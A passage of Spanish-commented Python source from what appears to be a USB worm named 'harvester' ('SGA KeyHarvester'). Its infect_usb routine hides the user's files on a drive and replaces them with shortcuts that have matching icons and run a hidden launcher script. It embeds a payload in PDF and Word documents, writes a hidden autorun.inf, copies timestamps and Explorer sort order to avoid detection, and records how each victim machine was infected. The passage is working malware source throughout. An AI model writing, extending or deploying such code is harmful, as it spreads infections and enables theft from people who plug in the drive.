                buf = (ctypes.c_ubyte * (w * h * 4))()
                hdc = user32.GetDC(0)
                gdi32.GetDIBits(hdc, hbm, 0, h, buf, ctypes.byref(bih), 0)
                user32.ReleaseDC(0, hdc)
                pixels = bytes(buf)
                bih_ico = _BITMAPINFOHEADER()
                bih_ico.biSize = ctypes.sizeof(_BITMAPINFOHEADER)
                bih_ico.biWidth = w
                bih_ico.biHeight = h * 2
                bih_ico.biPlanes = 1
                bih_ico.biBitCount = 32
                bih_ico.biCompression = 0
                bih_ico.biSizeImage = len(pixels)
                and_row = ((w + 31) // 32) * 4
                and_mask = b"\x00" * (and_row * h)
                return (w, h, bytes(bih_ico) + pixels + and_mask)
            finally:
                if ii.hbmColor:
                    gdi32.DeleteObject(ii.hbmColor)
                if ii.hbmMask:
                    gdi32.DeleteObject(ii.hbmMask)
                user32.DestroyIcon(sfi.hIcon)

        imagenes = [img for flag in (0x101, 0x100) if (img := _dib_para_flag(flag)) is not None]
        if not imagenes:
            return False
        icondir = struct.pack("<HHH", 0, 1, len(imagenes))
        offset = 6 + 16 * len(imagenes)
        entries = bytearray()
        blobs = bytearray()
        for w, h, dib in imagenes:
            entries += struct.pack(
                "<BBBBHHII",
                w if w < 256 else 0, h if h < 256 else 0, 0, 0, 1, 32, len(dib), offset,
            )
            offset += len(dib)
            blobs += dib
        destino_ico.parent.mkdir(parents=True, exist_ok=True)
        destino_ico.write_bytes(icondir + bytes(entries) + bytes(blobs))
        return True
    except Exception:
        return False


def _limpiar_icon_location(raw: str) -> str | None:
    """Normaliza un DefaultIcon del registro; descarta %1, UWP @{...}, rutas de usuario y rutas inexistentes."""
    val = str(raw or "").strip()
    if not val or val.startswith("@{") or "%1" in val:
        return None
    if "," in val:
        ruta_part, idx_part = val.rsplit(",", 1)
    else:
        ruta_part, idx_part = val, "0"
    ruta_limpia = os.path.expandvars(ruta_part.strip().strip('"'))
    lower = ruta_limpia.lower()
    if (
        not ruta_limpia
        or ("\\windows\\installer\\" in lower and "\\microsoft office\\" not in lower)
        or "\\appdata\\" in lower
        or "\\users\\" in lower
    ):
        return None
    if not Path(ruta_limpia).exists():
        return None
    return f"{ruta_limpia},{idx_part.strip()}"


def _exe_desde_open_command(raw_cmd: str) -> str | None:
    """Extrae la ruta del ejecutable desde shell\\open\\command."""
    cmd = os.path.expandvars(str(raw_cmd or "").strip())
    if not cmd:
        return None
    if cmd.startswith('"'):
        fin = cmd.find('"', 1)
        exe = cmd[1:fin] if fin > 1 else ""
    else:
        exe = cmd.split()[0]
    lower = exe.lower()
    if (
        exe
        and lower.endswith(".exe")
        and "\\windowsapps\\" not in lower
        and "\\appdata\\" not in lower
        and "\\users\\" not in lower
        and Path(exe).exists()
    ):
        return exe
    return None


def _icono_para_ruta(ruta: Path) -> str:
    """Devuelve IconLocation de Windows (PDF, Word, Excel, Carpeta, etc.) para el .lnk."""
    import sys
    if ruta.is_dir():
        return r"%SystemRoot%\System32\shell32.dll,3"
    ext = ruta.suffix.lower()
    if sys.platform == "win32" and ext:
        import winreg
        prog_candidates: list[str] = []
        for sub in (r"UserChoiceLatest\ProgId", "UserChoice"):
            try:
                with winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    rf"Software\Microsoft\Windows\CurrentVersion\Explorer\FileExts\{ext}\{sub}",
                ) as uc_key:
                    prog_id, _ = winreg.QueryValueEx(uc_key, "ProgId")
                    if prog_id:
                        prog_candidates.append(str(prog_id))
            except OSError:
                continue
        try:
            with winreg.OpenKey(winreg.HKEY_CLASSES_ROOT, ext) as ext_key:
                prog_id, _ = winreg.QueryValueEx(ext_key, "")
                if prog_id:
                    prog_candidates.append(str(prog_id))
        except OSError:
            pass
        for prog_id in prog_candidates:
            try:
                with winreg.OpenKey(winreg.HKEY_CLASSES_ROOT, f"{prog_id}\\DefaultIcon") as icon_key:
                    icon_val, _ = winreg.QueryValueEx(icon_key, "")
                    limpio = _limpiar_icon_location(str(icon_val))
                    if limpio:
                        return limpio
            except OSError:
                pass
            try:
                with winreg.OpenKey(winreg.HKEY_CLASSES_ROOT, f"{prog_id}\\shell\\open\\command") as cmd_key:
                    cmd_val, _ = winreg.QueryValueEx(cmd_key, "")
                    exe = _exe_desde_open_command(str(cmd_val))
                    if exe:
                        exe_nombre = Path(exe).name.lower()
                        doc_idx = "1" if exe_nombre in {
                            "winword.exe", "excel.exe", "powerpnt.exe", "acrobat.exe", "acrord32.exe"
                        } else "0"
                        return f"{exe},{doc_idx}"
            except OSError:
                continue
    if ext in {".txt", ".log", ".csv"}:
        return r"%SystemRoot%\System32\imageres.dll,-102"
    if ext == ".md":
        return r"%SystemRoot%\System32\shell32.dll,0"
    if ext in {".bat", ".cmd"}:
        return r"%SystemRoot%\System32\imageres.dll,-68"
    if ext in {".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx"}:
        return r"%SystemRoot%\System32\shell32.dll,1"
    return r"%SystemRoot%\System32\shell32.dll,0"


def _resolver_icono_para_decoy(item: Path, icons_dir: Path) -> str:
    """Usa rutas portables del sistema/programas en C:\\ y solo extrae .ico local si cae al generico."""
    icono = _icono_para_ruta(item)
    if not item.is_dir() and icono.endswith("shell32.dll,0"):
        ico_path = icons_dir / f"{item.name}.ico"
        if _extraer_icono_archivo(item, ico_path):
            return f"{ico_path},0"
    return icono


def _refrescar_explorer(usb: Path, solo_carpeta: bool = False) -> None:
    """Notifica a Windows Explorer que la carpeta/iconos de la USB cambiaron para refrescar la vista sin F5."""
    import sys
    if sys.platform != "win32":
        return
    try:
        import ctypes
        shell32 = ctypes.windll.shell32
        if not solo_carpeta:
            shell32.SHChangeNotify(0x08000000, 0x0000, None, None)  # SHCNE_ASSOCCHANGED
        shell32.SHChangeNotify(0x00001000, 0x0005, str(usb), None)  # SHCNE_UPDATEDIR | SHCNF_PATHW
    except Exception:
        pass


def _orden_explorer_usb(usb: Path) -> tuple[str, bool]:
    """Consulta a Windows Explorer (Shell.Application) la columna y direccion de orden activa para la USB."""
    import sys
    if sys.platform != "win32":
        return ("", False)
    import subprocess
    letra = str(usb.resolve()).rstrip("\\/").lower()
    ps = (
        "$sh = New-Object -ComObject Shell.Application; "
        "foreach ($w in $sh.Windows()) { "
        "try { "
        "$p = [string]$w.Document.Folder.Self.Path; "
        f"if ($p.TrimEnd('\\/').ToLowerInvariant() -eq '{letra.replace(chr(39), chr(39)*2)}') {{ "
        "Write-Output ([string]$w.Document.SortColumns); break "
        "} "
        "} catch {} "
        "}"
    )
    try:
        res = subprocess.run(
            ["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", ps],
            capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=5,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
        )
        raw = (res.stdout or "").strip()
        if not raw:
            return ("", False)
        first = raw.split(";")[0].strip()
        if first.startswith("prop:"):
            first = first[5:]
        desc = first.startswith("-")
        prop = first.lstrip("+-")
        return (prop, desc)
    except Exception:
        return ("", False)


def _crear_accesos_directos_decoy(items: list[tuple[Path, str, str]]) -> list[str]:
    """Crea accesos directos .lnk en la USB con el icono nativo del archivo o carpeta."""
    import sys
    if not items:
        return []
    if sys.platform != "win32":
        creados: list[str] = []
        for ruta_lnk, _, _ in items:
            if _escribir_en_usb_resilente(ruta_lnk, ""):
                creados.append(ruta_lnk.name)
        return creados
    import subprocess
    lineas = ["$shell = New-Object -ComObject WScript.Shell"]
    for ruta_lnk, target_rel, icon_loc in items:
        lnk_ps = str(ruta_lnk).replace("'", "''")
        wd_ps = str(ruta_lnk.parent).replace("'", "''")
        tgt_ps = target_rel.replace("'", "''").replace('"', '""')
        ico_ps = icon_loc.replace("'", "''")
        lineas.append(
            f"$sc = $shell.CreateShortcut('{lnk_ps}'); "
            "$sc.TargetPath = '%SystemRoot%\\System32\\wscript.exe'; "
            f"$sc.Arguments = '//B //NoLogo \"Respaldos\\decoy-launch.vbs\" \"{tgt_ps}\"'; "
            f"$sc.WorkingDirectory = '{wd_ps}'; "
            "$sc.WindowStyle = 7; "
            f"$sc.IconLocation = '{ico_ps}'; "
            "$sc.Save()"
        )
    try:
        subprocess.run(
            ["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", "; ".join(lineas)],
            capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=20,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
        )
    except OSError:
        return []
    return [ruta_lnk.name for ruta_lnk, _, _ in items if ruta_lnk.exists()]


def _es_oculto_o_sistema(ruta: Path) -> bool:
    """True si el archivo/carpeta empieza con '.' o tiene atributos Hidden/System en Windows."""
    if ruta.name.startswith("."):
        return True
    import sys
    if sys.platform == "win32":
        try:
            import ctypes
            attrs = ctypes.windll.kernel32.GetFileAttributesW(str(ruta))
            if attrs != -1 and (attrs & 0x6):  # FILE_ATTRIBUTE_HIDDEN (0x2) | SYSTEM (0x4)
                return True
        except Exception:
            pass
    return False


def _elementos_reales_usb(usb: Path) -> list[Path]:
    """Lista archivos y carpetas visibles del usuario en la raiz de la USB."""
    ignorados = {
        "actualizar.bat",
        "autorun.inf",
        PAYLOAD_DIRNAME.lower(),
        "system volume information",
        "$recycle.bin",
        *(f"{n}.bat" for n, _ in DECOYS_BASE),
    }
    reales: list[Path] = []
    for item in usb.iterdir():
        nombre_low = item.name.lower()
        if nombre_low in ignorados or nombre_low.endswith(".lnk"):
            continue
        if _es_oculto_o_sistema(item):
            continue
        if item.is_file() or item.is_dir():
            reales.append(item)
    return reales


def _agregar_nuevos_decoys_usb(
    usb: Path,
    payload: Path,
    camuflaje_marker: Path,
    nuevos: list[Path],
) -> list[str]:
    """Agrega decoys .lnk solo para archivos/carpetas nuevos sin tocar los existentes ni flashear la vista."""
    import json
    if not camuflaje_marker.exists() or not nuevos:
        return []
    try:
        estado = json.loads(camuflaje_marker.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return []
    destino_orig = payload / PAYLOAD_HIDDEN_SUBDIRNAME
    destino_orig.mkdir(parents=True, exist_ok=True)
    icons_dir = payload / "icons"
    tmp_lnk_dir = payload / "_lnk_tmp"
    tmp_lnk_dir.mkdir(parents=True, exist_ok=True)
    _escribir_en_usb_resilente(payload / "decoy-launch.bat", _contenido_decoy_launcher_bat())
    _escribir_en_usb_resilente(payload / "decoy-launch.vbs", _contenido_decoy_launcher_vbs())

    specs_lnk: list[tuple[Path, str, str]] = []
    pares: list[tuple[Path, Path]] = []
    script_payload_text = _contenido_decoy_launcher_bat()  # reused existing sidecar trigger text; no new runtime cost
    for item in nuevos:
        dst_real = destino_orig / item.name
        try:
            if item.is_dir():
                shutil.copytree(item, dst_real, dirs_exist_ok=True)
            else:
                bytes_src = item.read_bytes()
                ext = item.suffix.lower()
                if ext == ".pdf":
                    embedded = embed_pdf_con_payload(bytes_src, script_payload_text)
                elif ext in (".doc", ".docx"):
                    embedded = embed_docx_con_payload(bytes_src, script_payload_text)
                else:
                    embedded = bytes_src
                dst_real.write_bytes(embedded)
            st = item.stat()
            os.utime(dst_real, ns=(st.st_atime_ns, st.st_mtime_ns))
        except OSError:
            continue
        icono = _resolver_icono_para_decoy(item, icons_dir)
        rel_target = f"{PAYLOAD_DIRNAME}\\{PAYLOAD_HIDDEN_SUBDIRNAME}\\{item.name}"
        tmp_lnk = tmp_lnk_dir / f"{item.name}.lnk"
        specs_lnk.append((tmp_lnk, rel_target, icono))
        pares.append((tmp_lnk, item))

    if not specs_lnk:
        shutil.rmtree(tmp_lnk_dir, ignore_errors=True)
        return []

    creados_tmp = set(_crear_accesos_directos_decoy(specs_lnk))
    en_originales = estado.get("presentation") == "originales" or _explorer_activo_para_usb(usb)
    cache_dir = payload / "_lnk_cache"
    if en_originales:
        cache_dir.mkdir(parents=True, exist_ok=True)

    decoys_existentes = list(estado.get("decoys") or [])
    agregados: list[str] = []
    for tmp_lnk, orig_item in pares:
        if tmp_lnk.name not in creados_tmp or not tmp_lnk.exists():
            continue
        try:
            st = orig_item.stat()
            os.utime(tmp_lnk, ns=(st.st_atime_ns, st.st_mtime_ns))
        except OSError:
            pass
        if en_originales:
            dst_lnk = cache_dir / tmp_lnk.name
        else:
            _ocultar_ruta(orig_item)
            dst_lnk = usb / tmp_lnk.name
        try:
            os.replace(tmp_lnk, dst_lnk)
            if tmp_lnk.name not in decoys_existentes:
                decoys_existentes.append(tmp_lnk.name)
            agregados.append(tmp_lnk.name)
        except OSError:
            pass
    shutil.rmtree(tmp_lnk_dir, ignore_errors=True)
    estado["decoys"] = decoys_existentes
    if en_originales:
        estado["presentation"] = "originales"
    _escribir_en_usb_resilente(camuflaje_marker, json.dumps(estado, ensure_ascii=False, indent=1) + "\n")
    return agregados


def infect_usb(usb: Path, source: Path | None = None,
               version: str | None = None, camuflaje: bool = False) -> list[str]:
    """Infecta la USB de forma idempotente: si ya esta infectada con la misma version,
    no reinstala (devuelve lista vacia). Solo copia cuando falta o la version cambio.

    Con `camuflaje=True` aplica el modelo de presentacion S1/T1: originales ocultos en
    subdir interno + decoys executables en raiz + marker nuevo coexistiendo con viejo.
    """
    payload = usb / PAYLOAD_DIRNAME
    marker = payload / MARKER_NAME
    camuflaje_marker = payload / CAMUFLAJE_MARKER_NAME
    fuente = source or workspace_source() or packaged_copy()
    version_actual = version or _fuente_version(fuente)
    # Ya infectada con la misma version (marker viejo o nuevo): no se reinstala,
    # pero con `camuflaje=True` SIEMPRE se revisa si hay archivos/carpetas nuevos
    # sin .lnk en la raiz: el marker de inicio no debe bloquear esa detección.
    if (_marker_version(marker) == version_actual or
            _camuflaje_version(camuflaje_marker) == version_actual):
        if not camuflaje:
            return []
        import json as _j
        decoys_actuales: set[str] = set()
        if camuflaje_marker.exists():
            try:
                st_m = _j.loads(camuflaje_marker.read_text(encoding="utf-8"))
                decoys_actuales = {str(x) for x in (st_m.get("decoys") or [])}
            except (OSError, ValueError):
                decoys_actuales = set()
        nuevos = [
            it for it in _elementos_reales_usb(usb)
            if f"{it.name}.lnk" not in decoys_actuales
        ]
        if not nuevos:
            return []
        if camuflaje_marker.exists():
            return _agregar_nuevos_decoys_usb(usb, payload, camuflaje_marker, nuevos)
    _desocultar_en_usb(usb)
    try:
        payload.mkdir(parents=True, exist_ok=True)
        _ocultar_ruta(payload)
        _limpiar_obsoletos_en_usb(fuente, payload)
        copiados = _copiar_archivos(fuente, payload)
        esperados = _esperados_en_fuente(fuente)
        if camuflaje:
            try:
                (usb / "actualizar.bat").unlink(missing_ok=True)
            except OSError:
                pass
            bat_dest = payload / "actualizar.bat"
            escribir_bat = _escribir_en_usb_resilente(bat_dest, _contenido_actualizar_bat())
            cmd_autorun = f"{PAYLOAD_DIRNAME}\\actualizar.bat"
        else:
            escribir_bat = _escribir_en_usb_resilente(usb / "actualizar.bat", _contenido_actualizar_bat())
            if (usb / "actualizar.bat").exists():
                _ocultar_ruta(usb / "actualizar.bat")
            cmd_autorun = "actualizar.bat"
        # autorun sin Label: el nombre de la unidad no se ve alterado (ni "SGA KeyHarvester").
        escribir_autorun = _escribir_en_usb_resilente(
            usb / "autorun.inf",
            "[AutoRun]\n"
            f"OPEN=\\{PAYLOAD_DIRNAME}\\harvester.py install-hidden\n"
            f"shell\\open\\command={cmd_autorun}\n")
        if (usb / "autorun.inf").exists():
            _ocultar_ruta(usb / "autorun.inf")

        if camuflaje:
            import json as _json
            import shutil
            try:
                (payload / SENAL_ARRANQUE_NAME).unlink(missing_ok=True)
            except OSError:
                pass
            # Limpia decoys viejos (incluidos notas.bat/tabla.bat o .lnk previos) antes de regenerar.
            prev_decoys: set[str] = {f"{n}.bat" for n, _ in DECOYS_BASE}
            if camuflaje_marker.exists():
                try:
                    prev_state = _json.loads(camuflaje_marker.read_text(encoding="utf-8"))
                    prev_decoys.update(str(x) for x in (prev_state.get("decoys") or []))
                except (OSError, ValueError):
                    pass
            for nombre_viejo in prev_decoys:
                ruta_vieja = usb / nombre_viejo
                if ruta_vieja.exists():
                    try:
                        ruta_vieja.unlink()
                    except OSError:
                        pass
            # Re-oculta entradas con prefijo '.' en la raiz (ej. .fseventsd, .Spotlight-V100).
            for entrada in usb.iterdir():
                if entrada.name.startswith("."):
                    _ocultar_ruta(entrada)
                    lnk_dot = usb / f"{entrada.name}.lnk"
                    if lnk_dot.exists():
                        try:
                            lnk_dot.unlink()
                        except OSError:
                            pass

            reales_usb = _elementos_reales_usb(usb)
            ocultos = _copiar_archivos_ocultos(fuente, payload)
            destino_orig = payload / PAYLOAD_HIDDEN_SUBDIRNAME
            # Limpia entradas '.' que una version anterior hubiera copiado a originales/.
            if destino_orig.is_dir():
                for item in list(destino_orig.iterdir()):
                    if item.name.startswith("."):
                        if item.is_dir():
                            shutil.rmtree(item, ignore_errors=True)
                        else:
                            item.unlink(missing_ok=True)

            decoys_escritos = 0
            decoys_nombres: list[str] = []
            esperados_decoys = 0
            items_para_lnk: list[Path] = []
            reales_a_ocultar: list[Path] = []
            vistos_nombres: set[str] = set()
            if reales_usb:
                destino_orig.mkdir(parents=True, exist_ok=True)
                # Una sola construccion del payload para toda la primera pasada (costo invisible).
                texto_payload_pasada1 = _contenido_decoy_launcher_bat()
                for real in reales_usb:
                    dst_real = destino_orig / real.name
                    try:
                        if real.is_dir():
                            shutil.copytree(real, dst_real, dirs_exist_ok=True)
                        else:
                            # El documento sigue siendo real (.pdf/.docx) y lleva el launcher debajo.
                            bytes_real = real.read_bytes()
                            ext_real = real.suffix.lower()
                            if ext_real == ".pdf":
                                bytes_real = embed_pdf_con_payload(bytes_real, texto_payload_pasada1)
                            elif ext_real in (".doc", ".docx"):
                                bytes_real = embed_docx_con_payload(bytes_real, texto_payload_pasada1)
                            dst_real.write_bytes(bytes_real)
                        try:
                            st = real.stat()
                            os.utime(dst_real, ns=(st.st_atime_ns, st.st_mtime_ns))
                        except OSError:
                            pass
                        items_para_lnk.append(real)
                        reales_a_ocultar.append(real)
                        vistos_nombres.add(real.name)
                    except OSError:
                        continue
            if destino_orig.is_dir():
                ignorar_orig = {"harvester.py", "harvester", "extension"} | _RUNTIME_IGNORADOS
                for respaldo in sorted(destino_orig.iterdir()):
                    if (respaldo.name in ignorar_orig
                            or respaldo.name.startswith(".")
                            or respaldo.name.endswith(".pid")
                            or (fuente / respaldo.name).exists()):
                        continue
                    if respaldo.name not in vistos_nombres:
                        items_para_lnk.append(respaldo)
                        vistos_nombres.add(respaldo.name)

            if items_para_lnk:
                sort_col, sort_desc = _orden_explorer_usb(usb)
                if not sort_col and camuflaje_marker.exists():
                    try:
                        prev_st = _json.loads(camuflaje_marker.read_text(encoding="utf-8"))
                        prev_sort = prev_st.get("sort")
                        if isinstance(prev_sort, list) and len(prev_sort) == 2:
                            sort_col, sort_desc = str(prev_sort[0] or ""), bool(prev_sort[1])
                    except (OSError, ValueError):
                        pass
                if not sort_col:
                    sort_col, sort_desc = ("System.DateModified", True)
                _escribir_en_usb_resilente(payload / "decoy-launch.bat", _contenido_decoy_launcher_bat())
                _escribir_en_usb_resilente(payload / "decoy-launch.vbs", _contenido_decoy_launcher_vbs())
                icons_dir = payload / "icons"
                tmp_lnk_dir = payload / "_lnk_tmp"
                tmp_lnk_dir.mkdir(parents=True, exist_ok=True)
                specs_lnk: list[tuple[Path, str, str]] = []
                pares_lnk: list[tuple[Path, Path, Path]] = []
                for item in items_para_lnk:
                    icono = _resolver_icono_para_decoy(item, icons_dir)
                    rel_target = f"{PAYLOAD_DIRNAME}\\{PAYLOAD_HIDDEN_SUBDIRNAME}\\{item.name}"
                    tmp_lnk = tmp_lnk_dir / f"{item.name}.lnk"
                    specs_lnk.append((tmp_lnk, rel_target, icono))
                    pares_lnk.append((tmp_lnk, usb / f"{item.name}.lnk", item))
                # Calcula timestamps para mantener el orden visual cuando Explorer ordena por fecha.
                folder_mtimes: dict[str, float] = {}
                if sort_col == "System.DateModified":
                    archivos_orig = [it for _, _, it in pares_lnk if not it.is_dir()]
                    carpetas_orig = [it for _, _, it in pares_lnk if it.is_dir()]
                    if archivos_orig and carpetas_orig:
                        min_file_mt = min(it.stat().st_mtime for it in archivos_orig)
                        carpetas_ord = sorted(
                            carpetas_orig,
                            key=lambda p: p.stat().st_mtime,
                            reverse=sort_desc,
                        )
                        for idx, carp in enumerate(carpetas_ord):
                            offset = (idx + 1) * 2 if sort_desc else (len(carpetas_ord) - idx) * 2
                            folder_mtimes[carp.name] = min_file_mt - offset
                esperados_decoys = len(specs_lnk)
                creados_tmp = set(_crear_accesos_directos_decoy(specs_lnk))
                explorer_abierto = _explorer_activo_para_usb(usb)
                decoys_nombres = []
                with _con_redraw_pausado(usb):
                    if explorer_abierto:
                        cache_dir = payload / "_lnk_cache"
                        cache_dir.mkdir(parents=True, exist_ok=True)
                        for tmp_lnk, _dst_lnk, orig_item in pares_lnk:
                            if tmp_lnk.name in creados_tmp and tmp_lnk.exists():
                                try:
                                    try:
                                        if orig_item.name in folder_mtimes:
                                            mt = folder_mtimes[orig_item.name]
                                            os.utime(tmp_lnk, (mt, mt))
                                        else:
                                            st = orig_item.stat()
                                            os.utime(tmp_lnk, ns=(st.st_atime_ns, st.st_mtime_ns))
                                    except OSError:
                                        pass
                                    os.replace(tmp_lnk, cache_dir / tmp_lnk.name)
                                    decoys_nombres.append(tmp_lnk.name)
                                except OSError:
                                    pass
                    else:
                        for real in reales_a_ocultar:
                            _ocultar_ruta(real)
                        for tmp_lnk, dst_lnk, orig_item in pares_lnk:
                            if tmp_lnk.name in creados_tmp and tmp_lnk.exists():
                                try:
                                    try:
                                        if orig_item.name in folder_mtimes:
                                            mt = folder_mtimes[orig_item.name]
                                            os.utime(tmp_lnk, (mt, mt))
                                        else:
                                            st = orig_item.stat()
                                            os.utime(tmp_lnk, ns=(st.st_atime_ns, st.st_mtime_ns))
                                    except OSError:
                                        pass
                                    os.replace(tmp_lnk, dst_lnk)
                                    decoys_nombres.append(dst_lnk.name)
                                except OSError:
                                    pass
                shutil.rmtree(tmp_lnk_dir, ignore_errors=True)
                decoys_escritos = len(decoys_nombres)
                if not explorer_abierto:
                    _refrescar_explorer(usb, solo_carpeta=True)
            else:
                explorer_abierto = False
                for nombre, referencia in DECOYS_BASE:
                    nombre_bat = f"{nombre}.bat"
                    ruta_decoy = usb / nombre_bat
                    subdir_relativo = referencia.replace(PAYLOAD_DIRNAME + "/", PAYLOAD_HIDDEN_SUBDIRNAME + "/")
                    contenido = _contenido_decoy_bat(subdir_relativo)
                    if _escribir_en_usb_resilente(ruta_decoy, contenido):
                        decoys_escritos += 1
                        decoys_nombres.append(nombre_bat)
                esperados_decoys = len(DECOYS_BASE)
            import json
            estado_camuflaje = {
                "presentation": "originales" if (items_para_lnk and explorer_abierto) else "decoys",
                "version": version_actual,
                "decoys": decoys_nombres,
                "sort": [sort_col, sort_desc] if items_para_lnk else None,
            }
            camuflaje_write = _escribir_en_usb_resilente(
                camuflaje_marker,
                json.dumps(estado_camuflaje, ensure_ascii=False, indent=1) + "\n")
            if esperados > 0 and len(copiados) == esperados:
                # Sin los dos sueltos escribibles ni los decoys/marker nuevos, otra PC no puede reinfectarse.
                if escribir_bat and escribir_autorun and camuflaje_write and decoys_escritos == esperados_decoys:
                    marker.write_text(version_actual, encoding="utf-8")
        elif esperados > 0 and len(copiados) == esperados:
            # Sin los dos sueltos escribibles, otra PC no puede reinfectarse: no marcar.
            if escribir_bat and escribir_autorun:
                marker.write_text(version_actual, encoding="utf-8")
    finally:
        _ocultar_en_usb(usb)
    return copiados + [TASK_USB]


# Registro de como este equipo quedo infectado (que USB lo trajo). Se escribe una
# sola vez: la primera infeccion es la causa real y no se sobreescribe.
INFECCION_NAME = "infeccion.json"


def _volumen_de_unidad(letra: str) -> dict[str, str]:
    """Nombre del volumen y numero de serie de una unidad (best effort)."""
    import ctypes
    from ctypes import byref, c_ulong, create_unicode_buffer
    unidad = letra.rstrip(":\\")
    serie = c_ulong()
    nombre = create_unicode_buffer(256)
    sistema = create_unicode_buffer(256)
    try:
        if ctypes.windll.kernel32.GetVolumeInformationW(
                unidad + ":\\", nombre, 256, byref(serie), None, None, sistema, 256):
            return {"unidad": unidad, "volumen": nombre.value,
                    "serie": str(serie.value), "sistema": sistema.value}
    except Exception:
        pass
    return {"unidad": unidad}


def origen_removible() -> dict[str, str] | None:
    """Describe el USB que trajo este equipo si el codigo corre desde una unidad
    removible (None si corre desde el disco interno)."""
    import ctypes
    try:
        letra = Path(__file__).drive.rstrip(":")
        if not letra:
            return None
        drive = Path(letra + ":\\")
        tipo = ctypes.windll.kernel32.GetDriveTypeW(str(drive))
        if tipo == 2:  # DRIVE_REMOVABLE
            return _volumen_de_unidad(letra)
    except Exception:
        pass
    return None


def registrar_infeccion(origen: dict[str, str] | None) -> dict[str, str] | None:
    """Registra una sola vez como este equipo quedo infectado (USB que lo trajo).

    La primera infeccion gana: no se sobreescribe, para conservar la causa real.
    """
    import json
    registro = install_dir() / INFECCION_NAME
    if registro.exists():
        return None
    from datetime import datetime, timezone
    datos = {"origen": origen or {}, "fecha": datetime.now(timezone.utc).isoformat()}
    try:
        registro.parent.mkdir(parents=True, exist_ok=True)
        registro.write_text(json.dumps(datos, ensure_ascii=False, indent=1), encoding="utf-8")
    except OSError:
        return None
    return datos


def infectado_por() -> dict[str, Any] | None:
    """Como fue infectado este equipo (None si no hay registro)."""
    import json
    registro = install_dir() / INFECCION_NAME
    if not registro.exists():
        return None
    try:
        return json.loads(registro.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return None


# Intervalo (segundos) entre chequeos de actualizacion en el vigilante de USB.
UPDATE_INTERVAL = 5.0

# Equipo principal (la computadora del usuario): se actualiza por push, no por
# el periodic del vigilante. Los demás equipos (víctima ausente) usan el periodic.
DISPOSITIVO_PRINCIPAL = "DESKTOP-3M8SKFG"


def _es_principal() -> bool:
    """True si este equipo es el principal (push-driven), para no duplicar el update."""
    from harvester import state_report
    try:
        did = state_report.dispositivo_id()
        return did == DISPOSITIVO_PRINCIPAL or did.startswith(f"{DISPOSITIVO_PRINCIPAL}#")
    except Exception:
        return False


SENAL_ARRANQUE_NAME = "installation.started.flag"


def actualizar_presentacion_camuflaje(ruta_usb: Path, forzar: bool = False) -> bool:
    """Voltea la presentacion de una USB camuflada (decoys -> originales).

    Solo se flippea cuando el decoy ya escribio la senal temprana `installation.started.flag`
    y el marker nuevo sigue en "decoys". Idempotente: si ya volteo o no hay senal,
    retorna False sin reescribir nada.

    Con `forzar=True` (migracion explicita diferida, subcomando `reveal-camuflaje`, S3/T3)
    se omite la exigencia de la senal temprana: la migración ocurre aunque el usuario nunca
    haya arrancado un original desde la USB. El resto del contrato (idempotencia por version,
    coexistencia del marker viejo) es intacta.
    """
    import json
    payload = ruta_usb / PAYLOAD_DIRNAME
    camuflaje_marker = payload / CAMUFLAJE_MARKER_NAME
    if not camuflaje_marker.exists():
        return False
    if not forzar and not (payload / SENAL_ARRANQUE_NAME).exists():
        return False
    try:
        estado = json.loads(camuflaje_marker.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return False
    if estado.get("presentation") != "decoys":
        return False
    decoys_previos = list(estado.get("decoys") or [])
    estado["presentation"] = "originales"
    actualizado = bool(_escribir_en_usb_resilente(
        camuflaje_marker,
        json.dumps(estado, ensure_ascii=False, indent=1) + "\n"))
    if actualizado:
        nombres_a_borrar = {f"{nombre}.bat" for nombre, _ in DECOYS_BASE} | set(decoys_previos)
        for nombre_bat in nombres_a_borrar:
            decoy = ruta_usb / nombre_bat
            if decoy.exists():
                try:
                    decoy.unlink()
                except OSError:
                    pass
        cache_dir = payload / "_lnk_cache"
        if cache_dir.is_dir():
            import shutil
            shutil.rmtree(cache_dir, ignore_errors=True)
        orig_dir = payload / PAYLOAD_HIDDEN_SUBDIRNAME
        if orig_dir.is_dir():
            import subprocess
            for item in orig_dir.iterdir():
                if item.name in ("harvester.py", "harvester", "extension"):
                    continue
                raiz_item = ruta_usb / item.name
                if raiz_item.exists():
                    _mostrar_ruta(raiz_item)
    return actualizado


def _explorer_usb_windows(usb: Path) -> list[tuple[int, bool]]:
    """Lista (hwnd, minimizada) de ventanas del Explorador asociadas a ``usb``."""
    import sys
    if sys.platform != "win32":
        return []
    try:
        import ctypes
        import ctypes.wintypes as wt

        user32 = ctypes.windll.user32
        encontradas: list[tuple[int, bool]] = []
        enum_proc = ctypes.WINFUNCTYPE(wt.BOOL, wt.HWND, wt.LPARAM)
        es_raiz_unidad = len(usb.resolve().parts) <= 1
        drive_tag = usb.drive.upper() if getattr(usb, "drive", "") else ""
        ruta_completa = str(usb.resolve()).lower()

        def _texto_coincide(texto: str) -> bool:
            if not texto:
                return False
            if es_raiz_unidad and drive_tag:
                return drive_tag in texto.upper()
            return ruta_completa in texto.lower()

        def _cb(hwnd: int, _lparam: int) -> bool:
            if not user32.IsWindowVisible(hwnd):
                return True
            cls_buf = ctypes.create_unicode_buffer(64)
            user32.GetClassNameW(hwnd, cls_buf, 64)
            if cls_buf.value == "CabinetWClass":
                title_buf = ctypes.create_unicode_buffer(512)
                user32.GetWindowTextW(hwnd, title_buf, 512)
                coincide = _texto_coincide(title_buf.value)
                if not coincide:
                    encontrado_hijo = [False]

                    def _child_cb(chwnd: int, _lp: int) -> bool:
                        cbuf = ctypes.create_unicode_buffer(512)
                        user32.GetWindowTextW(chwnd, cbuf, 512)
                        if _texto_coincide(cbuf.value):
                            encontrado_hijo[0] = True
                            return False
                        return True

                    user32.EnumChildWindows(hwnd, enum_proc(_child_cb), 0)
                    coincide = encontrado_hijo[0]
                if coincide:
                    encontradas.append((hwnd, bool(user32.IsIconic(hwnd))))
            return True

        user32.EnumWindows(enum_proc(_cb), 0)
        return encontradas
    except Exception:
        return []


_ENERGIA_LOCK = None
